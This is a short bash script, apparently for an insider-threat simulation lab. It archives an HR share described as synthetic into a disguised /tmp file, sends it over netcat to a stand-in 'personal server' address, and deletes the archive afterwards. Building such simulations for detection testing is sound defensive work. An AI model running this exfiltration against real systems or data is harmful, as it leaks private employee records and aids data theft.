#!/usr/bin/env bash
# INSIDER-THREAT SIMULATION: user jdoe archives the HR share and sends it to the lab "personal server" with netcat.
# Run as jdoe on FS1. Data is synthetic. Start the receiver first on C2SIM:  nc -l 9001 > received-hr.tgz
set -euo pipefail
dest="${1:-198.51.100.50}"
archive="$(mktemp /tmp/.cache-XXXXXX.tgz)"
tar czf "${archive}" -C /srv/labshare hr
nc -q 1 "${dest}" 9001 < "${archive}"
rm -f -- "${archive}"
echo "simulated exfiltration done"
